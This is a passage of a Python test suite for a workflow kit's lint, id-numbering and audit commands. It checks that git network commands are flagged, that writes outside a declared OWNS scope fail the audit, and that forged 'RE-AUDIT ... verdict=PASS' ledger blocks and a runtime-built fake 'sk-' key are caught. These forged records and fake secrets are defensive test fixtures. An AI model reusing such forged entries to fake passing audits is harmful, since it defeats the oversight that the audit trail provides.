    miss = [l33(c) for c in ("git status", "git -C d diff --stat", "git -c core.pager=cat log -1")]
    check("card-lint L33 (K-01): `git -c k=v clone`, `git -C d fetch`, `git clone`, `git -C d pull` in a STEPS row give L33 `network command`; `git status`, `git -C d diff --stat`, `git -c k=v log -1` give none",
          all(hit) and not any(miss), (hit, miss))
    hit2 = [l33(c) for c in ('git -C "C:/Users/x/My Project" pull --ff-only', "git -C 'C:/a b' fetch", "git ls-remote origin",
                             "git remote update", "git -C d submodule update --init")]
    miss2 = [l33(c) for c in ('git -C "C:/a b" status', "git remote -v", "git submodule status", "git log --grep pull",
                              'git -C "C:/a b" log --grep fetch')]
    check("card-lint L33 (S-04): a quoted option value, `git ls-remote`, `git remote update`, `git submodule update` give L33 `network command`; `git -C \"C:/a b\" status`, `git remote -v`, `git submodule status`, `git log --grep pull|fetch` give none",
          all(hit2) and not any(miss2), (hit2, miss2))


def section_ids(work):
    """S-03 (2.9.3): next-id counts a bullet register row `- AUD-NN | ...`; prose bullets do not register ids."""
    G = new_project(work, "ids")
    led = G / ".hermes/plans/AUDIT_LEDGER.md"
    led.write_bytes(led.read_bytes() + b"\n- AUD-13 | MED | x\n- see AUD-98 | y\nsee AUD-99\n")
    _rc, out = aw(G, "next-id", "AUD")
    check("next-id (S-03): a `- AUD-13 | MED | x` bullet registers AUD-13; `- see AUD-98 | y` and `see AUD-99` do not -> `next-id AUD` prints AUD-14",
          out.strip().splitlines()[-1:] == ["AUD-14"], out)
    H = new_project(work, "ids_paren")   # AUD-199: the `- AUD-NNN (LOW, ...)` form of a register row
    led = H / ".hermes/plans/AUDIT_LEDGER.md"
    led.write_bytes(led.read_bytes() + b"\n- AUD-21 (LOW, MEASURED): x\n- T-041 (done): x\n- see AUD-98 (y)\nsee AUD-99 (z)\n")
    got = [aw(H, "next-id", k)[1].strip().splitlines()[-1:] for k in ("AUD", "T")]
    check("nid1 next-id (AUD-199): `- AUD-21 (LOW, ...)` and `- T-041 (done)` register their ids, an id inside prose does not -> AUD-22 and T-042",
          got == [["AUD-22"], ["T-042"]], got)
    I = new_project(work, "ids_forms")   # AUD-241: every form of a register row, taken by a census of a real ledger; each is judged alone
    led = I / ".hermes/plans/AUDIT_LEDGER.md"
    base = led.read_bytes()
    forms = ["- AUD-{n} | LOW | x", "- AUD-{n} (LOW, M-28): x", "- AUD-{n} MED OPEN | x", "- AUD-{n} LOW OPEN | x", "- AUD-{n} stays OPEN",
             "- AUD-{n} status 2: x", "- AUD-{n} FIXED. AUD-2 too", "- AUD-{n}, AUD-2: x", "- AUD-{n} -> FIXED", "- AUD-{n}: x", "- AUD-{n} | FIXED | x",
             "- STATUS AUD-{n} 2026-12-29: x", "- STATUS AUD-{n} / AUD-2", "- STATUS AUD-{n} FIXED (x)", "- STATUS: AUD-{n} clone half FIXED",
             "- 2026-12-01 STATUS AUD-{n} FIXED | x", "- 2026-12-01 AUD-{n} -> FIXED", "### 2026-12-01 STATUS AUD-{n} OPEN | x",
             "### 2026-12-01 AUD-{n} | MED | x", "### 2026-12-01 AUD-{n} STATUS | x", "## 2026-12-01 | AUD-{n} | x", "### AUD-{n} MED NEW | x",
             "| AUD-{n} | MED | x |", "AUD-{n} | MED | x", "1. AUD-{n} opened", "* AUD-{n} opened", "- **AUD-{n}** opened"]
    lost = []
    for f in forms:
        led.write_bytes(base + ("\n" + f.format(n=40) + "\n- Status: S-140 ACCEPTED. AUD-90 stays\n### ARCH-ACCEPT after AUD-91\n").encode("utf-8"))
        if aw(I, "next-id", "AUD")[1].strip().splitlines()[-1:] != ["AUD-41"]:
            lost.append(f)
    check("nid2 next-id (S-339): a line that begins with the id after list, heading, table, date or STATUS marks registers it, in every form of the census; an id later in a line does not",
          not lost, lost)


def section_audit_rerun(work):
    """S-08 (2.9.4): `audit T-NNN --check` = the acceptor's re-run: no ledger write, own gate file, the worker's RE-AUDIT blocks are not outside OWNS."""
    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    A = new_project(work, "auditcheck")
    ap = A / ".hermes/plans"
    aw(A, "gate", "baseline")
    aw(A, "ratchet", "--raise", "3", "--i-am-architect")
    put(A, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
    aw(A, "integrity", "--write-baseline", "--i-am-architect")
    aw(A, "start", "T-050")
    put(A, "src/a.py", "x = 1\n")
    rc0, out0 = aw(A, "audit", "T-050", env={"OWNS": "src/a.py"})
    keep = [ap / "AUDIT_LEDGER.md", A / ".aw/ledger.json", ap / "gate_output/audit-T-050.txt"]
    before = [p.read_bytes() for p in keep]
    rc1, out1 = aw(A, "audit", "T-050", "--check", env={"OWNS": "src/a.py"})
    check("a1 audit --check (S-08): after the worker's `audit T-050` (1 RE-AUDIT block) the re-run gives rc 0 `AUDIT PASS`, leaves AUDIT_LEDGER.md, .aw/ledger.json and audit-T-050.txt byte-identical and writes gate_output/audit-check-T-050.txt",
          rc0 == 0 and before[0].count(b"### RE-AUDIT ") == 1 and rc1 == 0 and out1.strip().splitlines()[-1:] == ["AUDIT PASS"]
          and [p.read_bytes() for p in keep] == before and (ap / "gate_output/audit-check-T-050.txt").is_file(), (out0, out1))
    (ap / "backups/task-start.d/T-050.end.json").write_text("{}\n", encoding="utf-8", newline="\n")  # S-119: an empty end record = window open (S-55), judged start -> now
    (ap / "AUDIT_LEDGER.md").write_bytes(before[0] + b"- AUD-99 | LOW | rogue line | OPEN\n")
    rc2, out2 = aw(A, "audit", "T-050", "--check", env={"OWNS": "src/a.py"})
    check("a2 audit --check (S-08): one more line after the RE-AUDIT block (`- AUD-99 | LOW | rogue line | OPEN`, no new heading) stays a write outside OWNS: rc 1, `AUDIT FAIL`, `OUT .hermes/plans/AUDIT_LEDGER.md`",
          rc2 == 1 and "AUDIT FAIL" in out2 and "OUT .hermes/plans/AUDIT_LEDGER.md" in out2, out2)
    B = new_project(work, "auditskip")
    aw(B, "gate", "baseline")
    aw(B, "ratchet", "--raise", "3", "--i-am-architect")
    put(B, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
    put(B, ".gitignore", "backups/\nkit_stage/\nkept/\n")
    aw(B, "integrity", "--write-baseline", "--i-am-architect")
    aw(B, "start", "T-050")
    for rel in ("src/a.py", "graphify-out/cache/x", "rtk/history.db", "kept/x"):
        put(B, rel, "x = 1\n")
    rc3, out3 = aw(B, "audit", "T-050", env={"OWNS": "src/a.py"})
    outs = [ln.split(None, 1)[1] for ln in out3.splitlines() if ln.startswith("    OUT ")]
    check("a3 audit (S-34, 2.9.5): the root tool caches graphify-out/ and rtk/ leave the OWNS fingerprint; a git-ignored kept/x stays OUT: rc 1, the only OUT line is `kept/x`",
          rc3 == 1 and outs == ["kept/x"], out3)
    O = {"OWNS": "src/a.py"}; rogue = b"- AUD-99 | LOW | rogue line | OPEN\n"
    def proj(name):
        P = new_project(work, name); aw(P, "gate", "baseline"); aw(P, "ratchet", "--raise", "3", "--i-am-architect")
        put(P, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE); aw(P, "integrity", "--write-baseline", "--i-am-architect")
        aw(P, "start", "T-050"); put(P, "src/a.py", "x = 1\n"); return P
    def add(p, b):
        p.write_bytes((p.read_bytes() if p.is_file() else b"") + b)
    C = proj("auditwin4"); aw(C, "audit", "T-050", env=O); aw(C, "start", "T-051"); put(C, "src/b.py", "x = 2\n")
    aw(C, "audit", "T-051", env={"OWNS": "src/b.py"}); rc4, out4 = aw(C, "audit", "T-050", "--check", env=O)
    check("a4 audit --check (S-35, 2.9.5): after a 2-card queue (T-050, then T-051) the re-run of T-050 judges its own window: no `task-start mismatch`, rc 0, `AUDIT PASS`",
          rc4 == 0 and "task-start mismatch" not in out4 and out4.strip().splitlines()[-1:] == ["AUDIT PASS"], out4)
    D = proj("auditwin5"); aw(D, "audit", "T-050", env=O); add(D / ".hermes/plans/AUDIT_LEDGER.md", rogue)
    rc5, out5 = aw(D, "audit", "T-050", "--check", env=O)
    check("a5 audit --check (S-35, 2.9.5): a ledger line appended after `audit T-050` is shown, never judged: `POST .hermes/plans/AUDIT_LEDGER.md`, rc 0, `AUDIT PASS`",
          rc5 == 0 and "    POST .hermes/plans/AUDIT_LEDGER.md" in out5 and out5.strip().splitlines()[-1:] == ["AUDIT PASS"], out5)
    E = proj("auditwin6"); dp = E / ".hermes/plans/DECISIONS.md"; add(dp, b"- D-99 inside the window\n")
    aw(E, "audit", "T-050", env=O); add(dp, b"- D-99 after the window\n"); rc6, out6 = aw(E, "audit", "T-050", "--check", env=O)
    check("a6 audit --check (S-35, 2.9.5): DECISIONS.md written inside the window and again after it: `OUT .hermes/plans/DECISIONS.md` and `POST .hermes/plans/DECISIONS.md`, rc 1, `AUDIT FAIL`",
          rc6 == 1 and "    OUT .hermes/plans/DECISIONS.md" in out6 and "    POST .hermes/plans/DECISIONS.md" in out6 and "AUDIT FAIL" in out6, out6)
    F = proj("auditwin7"); aw(F, "audit", "T-050", env=O); _rc7s, out7s = aw(F, "start", "T-050"); put(F, "src/c.py", "x = 3\n")
    rc7, out7 = aw(F, "audit", "T-050", "--check", env=O)
    check("a7 audit --check (S-41, S-55): a restart without --fresh keeps the first start but reopens the window (end record emptied): the post-restart write is OUT src/c.py (not POST), rc 1, `AUDIT FAIL`",
          rc7 == 1 and "RESTART T-050 (the first start stands; only the architect re-baselines)" in out7s
          and "    OUT src/c.py" in out7 and "    POST src/c.py" not in out7 and "AUDIT FAIL" in out7, (out7s, out7))
    G = proj("auditwin8"); aw(G, "audit", "T-050", env=O); aw(G, "audit", "T-050", env=O); add(G / ".hermes/plans/AUDIT_LEDGER.md", rogue)
    rc8, out8 = aw(G, "audit", "T-050", "--check", env=O)
    check("a8 audit --check (S-35, 2.9.5): two non-check audits of T-050, then a rogue ledger line: only [s0, s1) is read, so no OUT line, `POST .hermes/plans/AUDIT_LEDGER.md`, rc 0, `AUDIT PASS`",
          rc8 == 0 and "    OUT " not in out8 and "    POST .hermes/plans/AUDIT_LEDGER.md" in out8 and out8.strip().splitlines()[-1:] == ["AUDIT PASS"], out8)
    H = new_project(work, "auditwin9"); aw(H, "gate", "baseline"); aw(H, "ratchet", "--raise", "3", "--i-am-architect")
    put(H, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE); aw(H, "integrity", "--write-baseline", "--i-am-architect")
    _, st9 = aw(H, "start", "T-050"); put(H, "src/a.py", "x = 1\n"); aw(H, "audit", "T-050", env=O); rc9, out9 = aw(H, "audit", "T-050", env=O)
    check("a9 audit (S-36, 2.9.5): a second non-check `audit T-050` passes on the first one's RE-AUDIT block: rc 0, `AUDIT PASS`; `start` prints `OWNS='src/a.py' bash tools/re_audit.sh T-050`",
          rc9 == 0 and out9.strip().splitlines()[-1:] == ["AUDIT PASS"] and "OWNS='src/a.py' bash tools/re_audit.sh T-050" in st9, (st9, out9))
    J = proj("auditwin10"); aw(J, "audit", "T-051", env=O); rc10, out10 = aw(J, "audit", "T-050", env=O); rc11, out11 = aw(J, "audit", "T-050", "--check", env=O)
    check("a10 audit (S-36, 2.9.5): a RE-AUDIT block of T-051 inside T-050's window stays a write outside OWNS: `audit T-050` and `audit T-050 --check` both print `OUT .hermes/plans/AUDIT_LEDGER.md`, rc 1",
          rc10 == 1 and rc11 == 1 and "    OUT .hermes/plans/AUDIT_LEDGER.md" in out10 and "    OUT .hermes/plans/AUDIT_LEDGER.md" in out11, (out10, out11))

    K = proj("auditprov11")
    aw(K, "start", "T-049"); rcK0, outK0 = aw(K, "audit", "T-049", env={"OWNS": "src/a.py"})
    aw(K, "start", "T-050"); put(K, "src/a.py", "x = 1\n")
    L11 = K / ".hermes/plans/AUDIT_LEDGER.md"; raw11 = L11.read_bytes(); i11 = raw11.find(b"ledger")
    assert i11 >= 0
    L11.write_bytes(raw11[:i11] + b"LEDGER" + raw11[i11 + 6:])
    add(L11, b"\n### RE-AUDIT 2026-11-27T09:00:00+0200 after T-050\n- GATE OK count=3 min=3\n- INTEGRITY OK frozen=0 metrics=0 core=20\n- secrets=OK owns=ok (1 changed, 0 deleted, all in OWNS) state=OK\n- verdict=PASS\n")
    rcKc, outKc = aw(K, "audit", "T-050", env=O); rcKk, outKk = aw(K, "audit", "T-050", "--check", env=O)
    check("a11 ledger provenance (S-40): a same-length rewrite before the closing audit makes that audit AND the acceptor --check fail with OUT AUDIT_LEDGER.md (2.9.5 --check passed it)",
          rcK0 == 0 and rcKc == 1 and rcKk == 1 and "    OUT .hermes/plans/AUDIT_LEDGER.md" in outKk, (outKc, outKk))
    F = proj("auditprov12"); L12 = F / ".hermes/plans/AUDIT_LEDGER.md"
    forged = b"\n### RE-AUDIT 2026-11-27T09:00:00+0200 after T-050\n- GATE OK count=3 min=3\n- INTEGRITY OK frozen=0 metrics=0 core=20\n- secrets=OK owns=ok (1 changed, 0 deleted, all in OWNS) state=OK\n- verdict=PASS\n"
    add(L12, forged)
    rcF1, outF1 = aw(F, "audit", "T-050", env=O); rcF2, outF2 = aw(F, "audit", "T-050", env=O); rcFk, outFk = aw(F, "audit", "T-050", "--check", env=O)
    check("a12 ledger provenance (S-40): a foreign RE-AUDIT-shaped append is never blessed: closing, second non-check and --check all FAIL with OUT AUDIT_LEDGER.md (2.9.5's second audit and --check passed)",
          rcF1 == 1 and rcF2 == 1 and rcFk == 1 and all("    OUT .hermes/plans/AUDIT_LEDGER.md" in x for x in (outF1, outF2, outFk)), (outF1, outF2, outFk))
    L = proj("auditprov13"); aw(L, "audit", "T-050", env=O); aw(L, "start", "T-051"); put(L, "src/b.py", "x = 2\n")
    aw(L, "audit", "T-051", env={"OWNS": "src/b.py"}); rcL, outL = aw(L, "audit", "T-050", "--check", env=O)
    import json as _json
    blocks13 = _json.loads((L / ".aw/ledger.json").read_text(encoding="utf-8")).get("blocks", [])
    check("a13 ledger provenance (S-40): a card's own recorded closing block plus a LATER card's recorded block leaves the first --check green, with POST ledger and both task records",
          rcL == 0 and "    OUT " not in outL and "    POST .hermes/plans/AUDIT_LEDGER.md" in outL
          and [b.get("task") for b in blocks13] == ["T-050", "T-051"] and all(b.get("off") >= 0 and b.get("len") > 0 and len(b.get("sha", "")) == 64 for b in blocks13), (outL, blocks13))
    G = proj("auditprov14"); aw(G, "audit", "T-050", env=O)
    st14p = G / ".aw/ledger.json"; st14 = _json.loads(st14p.read_text(encoding="utf-8")); st14.pop("blocks", None)
    st14p.write_text(_json.dumps(st14, indent=1, sort_keys=True) + "\n", encoding="utf-8", newline="\n")
    rcG, outG = aw(G, "audit", "T-050", env=O)
    check("a14 legacy ledger anchor (S-40): a non-check audit with no blocks key uses the old shape check and prints `NOTE legacy ledger anchor: no block records; shape check only (AUD-63)`; a legitimate card stays green",
          rcG == 0 and "NOTE legacy ledger anchor: no block records; shape check only (AUD-63)" in outG and "AUDIT PASS" in outG, (rcG, outG.splitlines()))

    V = new_project(work, "auditlegacy15"); aw(V, "gate", "baseline"); aw(V, "ratchet", "--raise", "3", "--i-am-architect")
    put(V, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
    put(V, "graphify-out/cache/x", "x\n"); put(V, "rtk/history.db", "h\n")
    aw(V, "integrity", "--write-baseline", "--i-am-architect"); aw(V, "start", "T-050")
    for rec15 in (V / ".aw/task-start", V / ".hermes/plans/backups/task-start.d/T-050.json"):
        d15 = json.loads(rec15.read_text(encoding="utf-8"))
        for k15 in ("graphify-out/cache/x", "rtk/history.db"):
            s15 = (V / k15).lstat(); d15["files"][k15] = [s15.st_size, s15.st_mtime_ns]  # what a <= 2.9.4 start recorded
        d15.pop("sha", None); d15.pop("copy", None)
        rec15.write_text(json.dumps(d15, indent=1, sort_keys=True) + "\n", encoding="utf-8", newline="\n")
    for c15 in (Path.home() / ".aw-kit/start").glob(V.name + "-*/T-050.sha256"):
        c15.unlink()   # S-326: a <= 2.9.4 start had no outside copy either
    put(V, "src/a.py", "x = 1\n"); put(V, "tools/zz.py", "z = 1\n")
    rcV, outV = aw(V, "audit", "T-050", "--check", env=O)
    outsV = [ln.split(None, 1)[1] for ln in outV.splitlines() if ln.startswith("    OUT ")]
    check("a15 legacy snapshot (S-41): old graphify-out/ and rtk/ keys (record written as by <= 2.9.4) are dropped before comparing; real OUT tools/zz.py remains visible and the cache files stay on disk",
          rcV == 1 and outsV == ["tools/zz.py"] and (V / "graphify-out/cache/x").is_file() and (V / "rtk/history.db").is_file(), (outV, outsV))
    W = proj("auditwindow16"); aw(W, "audit", "T-050", env=O); aw(W, "start", "T-051"); put(W, "src/b.py", "x = 2\n")
    aw(W, "audit", "T-051", env={"OWNS": "src/b.py"})
    end16 = W / ".hermes/plans/backups/task-start.d/T-050.end.json"; before16 = end16.read_bytes()
    rcW, outW = aw(W, "audit", "T-050", env=O)
    check("a16 window kept (S-41): a non-check audit of a non-active card leaves the older end record byte-identical and prints `NOTE window kept: .aw/task-start is T-051`",
          end16.read_bytes() == before16 and "NOTE window kept: .aw/task-start is T-051" in outW, (end16.read_bytes() == before16, outW.splitlines()))
    R = proj("auditrestart17"); put(R, "src/evil.py", "evil = 1\n")
    _rcR, outR = aw(R, "start", "T-050"); rcR1, outR1 = aw(R, "audit", "T-050", env=O)
    _rcRF, outRF0 = aw(R, "start", "T-050", "--fresh", "--i-am-architect"); rcRF, outRF = aw(R, "audit", "T-050", env=O)
    check("a17 restart baseline (S-41): without --fresh the first start stands and an earlier evil write stays OUT; with --fresh the new snapshot is accepted and the audit passes",
          "RESTART T-050 (the first start stands; only the architect re-baselines)" in outR and rcR1 == 1 and "    OUT src/evil.py" in outR1
          and "START T-050" in outRF0 and rcRF == 0 and "AUDIT PASS" in outRF, (outR, outR1, outRF0, outRF))
    X = proj("auditcard18"); cp18 = X / ".hermes/plans/cards/T-050.md"; cp18.write_bytes(cp18.read_bytes() + b"\n<!-- deliberate card edit -->\n")
    rcX, outX = aw(X, "audit", "T-050", "--check", env=O)
    check("a18 card provenance (S-41): editing the card after start prints `CARD-CHANGED <path>` and fails, naming --fresh for a deliberate re-baseline",
          rcX == 1 and "CARD-CHANGED" in outX and "--fresh" in outX and "AUDIT FAIL" in outX, outX)

    J = new_project(work, "auditmtime19"); aw(J, "gate", "baseline"); aw(J, "ratchet", "--raise", "3", "--i-am-architect")
    rp19 = J / ".aw/ratchet.json"; before19 = rp19.stat().st_mtime_ns
    aw(J, "ratchet"); after19 = rp19.stat().st_mtime_ns
    check("a19 read-only jload (S-42a): `aw.py ratchet` leaves ratchet.json mtime_ns byte-for-byte unchanged (2.9.5's _fresh os.utime moved it)",
          before19 == after19, (before19, after19))
    P = proj("auditpost20"); aw(P, "audit", "T-050", env=O); add(P / ".hermes/plans/DECISIONS.md", b"- D-99 after the window\n")
    rcP, outP = aw(P, "audit", "T-050", "--check", env=O)
    post20 = [ln for ln in outP.splitlines() if ln.startswith("    POST ")]
    self_noise = (".aw/baseline.json", ".aw/ratchet.json", ".hermes/plans/AUDIT_LEDGER.md",
                  ".hermes/plans/gate_output/audit-T-050.txt", ".hermes/plans/gate_output/audit-check-T-050.txt")
    check("a20 POST signal (S-42a): the five self-inflicted POST paths are filtered; a real post-window DECISIONS.md remains and --check passes",
          rcP == 0 and post20 == ["    POST .hermes/plans/DECISIONS.md"] and not any(any(n in ln for n in self_noise) for ln in post20), (outP, post20))

    E = new_project(work, "effortparse21"); kp21 = E / "tools/kit.env"; base21 = kp21.read_text(encoding="utf-8")
    def eff21(text):
        kp21.write_text(text, encoding="utf-8", newline="")
        return sh([sys.executable, "-I", "-B", "tools/effort.py", "stage", "--plan", "--level"], cwd=E)
    rcU, outU = eff21(re.sub(r"(?m)^EFFORT_PLAN=.*$", "EFFORT_PLAN=ultra", base21))
    rcBad, outBad = eff21(re.sub(r"(?m)^EFFORT_PLAN=.*$", "EFFORT_PLAN=Ultra", base21))
    rcSpace, outSpace = eff21(re.sub(r"(?m)^EFFORT_PLAN=.*$", "EFFORT_PLAN = ultra", base21))
    rcLast, outLast = eff21(base21 + "\nEFFORT_PLAN=ultra\n")
    note21 = "[kit.env EFFORT_PLAN=Ultra ignored: levels are low|medium|high|ultra]"
    check("a21 EFFORT_PLAN parser (S-42b): lowercase ultra prints ultra; spaces around the key and a later duplicate use the same last-wins parser; invalid `Ultra` falls back to medium AND prints the ignore note (stderr under --level)",
          rcU == 0 and outU.strip() == "ultra" and rcSpace == 0 and outSpace.strip() == "ultra" and rcLast == 0 and outLast.strip() == "ultra"
          and rcBad == 0 and "medium" in outBad and note21 in outBad, (outU, outBad, outSpace, outLast))
    lines21 = [x for x in base21.splitlines() if re.match(r"\s*EFFORT_PLAN\s*=", x)]
    rcDef, outDef = eff21(base21)
    check("a21b payload default EFFORT_PLAN (S-210, AUD-195): the unedited kit.env of a new project holds exactly one EFFORT_PLAN line, `EFFORT_PLAN=medium`, and `effort.py stage --plan --level` on it prints medium with rc 0",
          lines21 == ["EFFORT_PLAN=medium"] and rcDef == 0 and outDef.strip() == "medium", (lines21, rcDef, outDef))
    T = new_project(work, "lintties22"); put(T, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
    code22 = r'''import sys, json
sys.path.insert(0, sys.argv[1])
import cardlint as c
c.FAMILY = [("L99", "W", "cmd", "RC", None, r"print", "zeta"), ("L99", "W", "cmd", "RC", None, r"print", "alpha")]
rows = c.lint_card(__import__("pathlib").Path(sys.argv[2]), 0, [], {"proof": ""})
print(json.dumps([x for x in rows if x[1] == "L99"]))
'''
    outs22 = [sh([sys.executable, "-I", "-B", "-c", code22, KIT / "payload/tools", T / ".hermes/plans/cards/T-050.md"], cwd=work)[1] for _ in range(8)]
    import json as _json22
    rows22 = [_json22.loads(x) for x in outs22]
    check("a22 deterministic card-lint ties (S-42b): eight fresh interpreters print the same L99 fixture bytes, ordered by (line, rule, severity, message)",
          len(set(outs22)) == 1 and [x[3] for x in rows22[0]] == ["alpha", "zeta"], outs22)
    Q = new_project(work, "askhelp23"); qp23 = Q / ".hermes/plans/QUESTIONS.md"; before23 = qp23.read_bytes()
    rcQ1, outQ1 = aw(Q, "ask", "--help"); rcQ2, outQ2 = aw(Q, "answer", "Q-001", "--help")
    check("a23 help writes nothing (S-42b): `aw.py ask --help` and `aw.py answer Q-001 --help` print usage, exit 2 and leave QUESTIONS.md byte-identical",
          rcQ1 == 2 and rcQ2 == 2 and "usage:" in outQ1 and "usage:" in outQ2 and qp23.read_bytes() == before23, (outQ1, outQ2))
    Y = proj("auditlegacy24"); aw(Y, "audit", "T-050", env=O); aw(Y, "audit", "T-050", env=O)
    yp24 = Y / ".aw/ledger.json"; st24 = _json.loads(yp24.read_text(encoding="utf-8")); st24.pop("blocks", None)
    yp24.write_text(_json.dumps(st24, indent=1, sort_keys=True) + "\n", encoding="utf-8", newline="\n")  # = a 2.9.5 state
    put(Y, ".hermes/plans/cards/T-051.md", (Y / ".hermes/plans/cards/T-050.md").read_text(encoding="utf-8").replace("T-050", "T-051"))
    aw(Y, "start", "T-051"); put(Y, "src/b.py", "x = 2\n"); aw(Y, "audit", "T-051", env={"OWNS": "src/b.py"})
    rcY, outY = aw(Y, "audit", "T-050", "--check", env=O)
    forged24 = b"\n### RE-AUDIT 2026-01-01T00:00:00+0000 after T-051\n- verdict=PASS\n"
    add(Y / ".hermes/plans/AUDIT_LEDGER.md", forged24); aw(Y, "audit", "T-051", env={"OWNS": "src/b.py"})
    rcY2, outY2 = aw(Y, "audit", "T-051", "--check", env={"OWNS": "src/b.py"})
    check("a24 legacy window (S-55): after the first new append, `--check` of a card whose window holds its own 2.9.5-era RE-AUDIT blocks stays green with the legacy NOTE and no ledger OUT; a RE-AUDIT-shaped block forged after legacy_end inside a later window still fails",
          rcY == 0 and "NOTE legacy ledger anchor: no block records; shape check only (AUD-63)" in outY and "    OUT .hermes/plans/AUDIT_LEDGER.md" not in outY
          and rcY2 == 1 and "    OUT .hermes/plans/AUDIT_LEDGER.md" in outY2, (outY, outY2))
    Z = proj("auditcard25"); put(Z, ".hermes/plans/cards/T-051.md", (Z / ".hermes/plans/cards/T-050.md").read_text(encoding="utf-8").replace("T-050", "T-051") + "\n<!-- another card -->\n")
    aw(Z, "start", "T-051"); rcZ, outZ = aw(Z, "audit", "T-050", env=O)
    check("a25 card record (S-55): a non-check `audit T-050` while .aw/task-start is T-051 prints the task-start NOTE and fails, but no `CARD-CHANGED` line for an untouched card",
          "CARD-CHANGED" not in outZ and ".aw/task-start is 'T-051', not 'T-050'" in outZ and rcZ == 1, outZ)
    UM = "UNMEASURABLE no recorded window for T-050"
    N = proj("auditnowin26"); (N / ".hermes/plans/backups/task-start.d/T-050.json").unlink(); rcN, outN = aw(N, "audit", "T-050", "--check", env=O)
    check("a26 no window (S-119, P-22): `audit T-050 --check` with .aw/task-start = T-050 but no task-start.d record prints exactly the one UNMEASURABLE line, rc 1, no `OWNS` text (mutant: `rec = cs or start_rec()` fallback kept)",
          rcN == 1 and outN.strip().splitlines() == [UM] and "OWNS" not in outN, outN)
    M = proj("auditnowin27"); aw(M, "audit", "T-050", env=O); mp27 = M / ".hermes/plans/backups/task-start.d/T-050.end.json"
    d27 = _json.loads(mp27.read_text(encoding="utf-8")); d27["start_t0"] = "x"; mp27.write_text(_json.dumps(d27), encoding="utf-8", newline="\n")
    rcM, outM = aw(M, "audit", "T-050", "--check", env=O)
    check("a27 end record of another window (S-119): an end.json whose start_t0 differs from the start's t0 prints the same one line, rc 1 (mutant: the start_t0 comparison dropped)",
          rcM == 1 and outM.strip().splitlines() == [UM], outM)
    R = proj("auditnowin28"); put(R, "src/a.py", "x = 2\n"); rcR, outR = aw(R, "audit", "T-050", "--check", env=O)
    check("a28 empty end record (S-119, S-55): a restarted/open window (end.json = {}) is judged start -> now as before: no UNMEASURABLE, OWNS ok, rc 0, `AUDIT PASS` (mutant: an empty end treated as a mismatch)",
          rcR == 0 and "UNMEASURABLE" not in outR and outR.strip().splitlines()[-1:] == ["AUDIT PASS"], outR)
    S = proj("auditnowin29"); aw(S, "audit", "T-050", env=O); rcS, outS = aw(S, "audit", "T-050", "--check", env=O)
    check("a29 recorded window (S-119): after the closing `audit T-050` the re-run prints no UNMEASURABLE line, `OWNS ok`, rc 0, `AUDIT PASS` (mutant: the line printed after the OWNS lines or for every --check)",
          rcS == 0 and "UNMEASURABLE" not in outS and "OWNS ok" in outS and outS.strip().splitlines()[-1:] == ["AUDIT PASS"], outS)

    # ---- S-280: the audit blames only the card
    key, key2 = "sk-" + "A1b2C3d4" * 3, "sk-" + "Z9y8X7w6" * 3   # built here: this file holds no matching literal
    def last(out):
        return out.strip().splitlines()[-1:]
    def card(name, pre=(), env=""):
        P = new_project(work, name)
        if env:
            add(P / "tools/kit.env", f"\n{env}\n".encode("utf-8"))
        for rel, data in pre:
            put(P, rel, data)
        aw(P, "gate", "baseline"); aw(P, "ratchet", "--raise", "3", "--i-am-architect")
        put(P, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE); aw(P, "integrity", "--write-baseline", "--i-am-architect")
        aw(P, "start", "T-050"); put(P, "src/a.py", "x = 1\n"); return P

    P = card("s280live1", [("data.db", "1\n")], "LIVE_FILES=data.db"); put(P, "data.db", "1\n2\n")
    rc, out = aw(P, "audit", "T-050", env=O)
    check("s280-l1 LIVE_FILES: a named live file that moved is not counted: `LIVE data.db`, no OUT line, rc 0, `AUDIT PASS`",
          rc == 0 and "LIVE data.db" in out.splitlines() and "    OUT " not in out and last(out) == ["AUDIT PASS"], out)
    put(P, "other.db", "3\n"); rc, out = aw(P, "audit", "T-050", env=O)
    check("s280-l2 LIVE_FILES: any other file that moved still counts: `OUT other.db` and no `OUT data.db`, rc 1",
          rc == 1 and "    OUT other.db" in out and "    OUT data.db" not in out and "LIVE data.db" in out, out)
    wrong = ["*.db", "data.d?", "[d]ata.db", "src", "src/", "../x", "./data.db", "/abs/x", "C:/x", "a\\b", ".aw/ratchet.json", ".hermes/plans/WORKLOG.md", "tools/aw.py", "Tests/test_a.py"]
    P = card("s280live3", [("data.db", "1\n")], "LIVE_FILES=" + ",".join(wrong)); put(P, "data.db", "1\n2\n")
    rc, out = aw(P, "audit", "T-050", env=O)
    check("s280-l3 LIVE_FILES: a wildcard, folder, absolute path, `.`/`..`, backslash or .aw/ .hermes/ tools/ tests/ entry fails the audit and is named; nothing is exempted (`OUT data.db`)",
          rc == 1 and all(f"LIVE-FILES-BAD {w!r} " in out for w in wrong) and "    OUT data.db" in out and last(out)[0].startswith("AUDIT FAIL"), out)
    P = card("s280live4", [("data.db", "1\n")], "LIVE_FILES=*.db")
    rc, out = aw(P, "audit")
    check("s280-l4 LIVE_FILES: an audit without a card id fails on a wildcard entry too", rc == 1 and "LIVE-FILES-BAD '*.db'" in out, out)
    P = card("s280live5", [("data.db", "1\n")], "LIVE_FILES=data.db"); (P / "data.db").unlink()
    rc, out = aw(P, "audit", "T-050", env=O)
    check("s280-l5 LIVE_FILES: a deleted live file still counts: `OUT data.db (deleted)`, rc 1", rc == 1 and "    OUT data.db (deleted)" in out, out)

    P = card("s280restart1"); aw(P, "audit", "T-050", env=O); rc, out = aw(P, "start", "T-050")
    check("s280-r1 RESTART after a card that wrote only inside OWNS (its own RE-AUDIT block included) prints no MOVED line",
          rc == 0 and "RESTART T-050" in out and "MOVED" not in out, out)
    for i in range(12):
        put(P, f"src/new{i:02}.py", "y = 1\n")
    put(P, ".aw/ratchet.json", '{"min_tests": 99}\n'); rc, out = aw(P, "start", "T-050")
    moved = [x for x in out.splitlines() if x.startswith("    MOVED ")]
    check("s280-r2 RESTART with moved state and files: says the audit will FAIL on them and that `--fresh` is the architect's order, names the state file first, prints at most 10, rc 0",
